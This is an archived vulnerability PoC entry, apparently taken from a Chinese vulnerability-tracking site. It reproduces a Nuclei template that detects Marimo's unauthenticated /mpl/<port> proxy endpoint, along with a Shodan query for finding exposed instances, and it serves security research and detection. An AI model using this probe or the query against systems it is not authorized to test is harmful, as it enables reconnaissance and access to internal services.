---
title: 'marimo-proxy-abuse: Marimo > 0.9.20 - Proxy Abuse'
cve: ''
severity: 中危
type: ''
vendor: marimo-team
product: Marimo Proxy Abuse
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/marimo-proxy-abuse.yaml
biupoc_url: https://poc.biu.life/ti/cN69qmFxH2D0X40ZeqFye1OCslsByS8D-WIsgIHaP-02lD7zwLKqDB-A4z1Mgv30U-bi41kJBxJzzKq6ciPWF1o
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/marimo-proxy-abuse.yaml
- https://github.com/marimo-team/marimo/security/advisories/GHSA-xjv7-6w92-42r7
- https://cve.imfht.com/poc_detail/60fef87ba54124eaa52b2cf6f4750209552d51cc?lang=en
- https://advisories.gitlab.com/pypi/marimo/GHSA-xjv7-6w92-42r7/
- https://s4e.io/tools/marimo-0920-proxy-abuse-2620
- https://docs.marimo.io/security/
- https://cve.imfht.com/poc_detail/60fef87ba54124eaa52b2cf6f4750209552d51cc
---

# marimo-proxy-abuse: Marimo > 0.9.20 - Proxy Abuse

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cN69qmFxH2D0X40ZeqFye1OCslsByS8D-WIsgIHaP-02lD7zwLKqDB-A4z1Mgv30U-bi41kJBxJzzKq6ciPWF1o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Marimo Proxy Abuse
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

The /mpl/<port>/<route> endpoint, which is accessible without authentication on default Marimo installations allows for external attackers to reach internal services and arbitrary ports.

## PoC

```yaml
id: marimo-proxy-abuse

info:
  name: Marimo > 0.9.20 - Proxy Abuse
  author: ritikchaddha
  severity: medium
  description: |
    The /mpl/<port>/<route> endpoint, which is accessible without authentication on default Marimo installations allows for external attackers to reach internal services and arbitrary ports.
  impact: |
    This vulnerability, as it can be used to bypass firewalls and access internal services that are intended to be local-only. The level of impact depends entirely on what services are running and accessible on the local machine.
  remediation: |
    Upgrade to Marimo version 0.16.4 or later which adds authentication validation to the
  reference:
    - https://github.com/marimo-team/marimo/security/advisories/GHSA-xjv7-6w92-42r7
    - https://github.com/marimo-team/marimo
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:N
    cvss-score: 6.5
    cwe-id: CWE-400
  metadata:
    verified: true
    max-request: 1
    vendor: marimo-team
    product: marimo
    shodan-query: http.favicon.hash:-1864630356
  tags: cve,cve2026,marimo,proxy-abuse

http:
  - raw:
      - |
        GET /mpl/1234 HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Connection refused"}'
          - 'detail":'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 500
# digest: 4a0a00473045022100932b9823f1892e37b4b8a4d63afb58be83e2be3e12980a9b99c35f79875c8f0402205d9fe23944340399cb2fdb563d0d207110613837128dba07b4b5eae551ca64ef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_marimo-proxy-abuse-marimo-0-9-20-proxy-abuse.yaml`](../../pocs/2026/2026_marimo-proxy-abuse-marimo-0-9-20-proxy-abuse.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/marimo-proxy-abuse.yaml
- https://github.com/marimo-team/marimo/security/advisories/GHSA-xjv7-6w92-42r7
- https://cve.imfht.com/poc_detail/60fef87ba54124eaa52b2cf6f4750209552d51cc?lang=en
- https://advisories.gitlab.com/pypi/marimo/GHSA-xjv7-6w92-42r7/
- https://s4e.io/tools/marimo-0920-proxy-abuse-2620
- https://docs.marimo.io/security/
- https://cve.imfht.com/poc_detail/60fef87ba54124eaa52b2cf6f4750209552d51cc
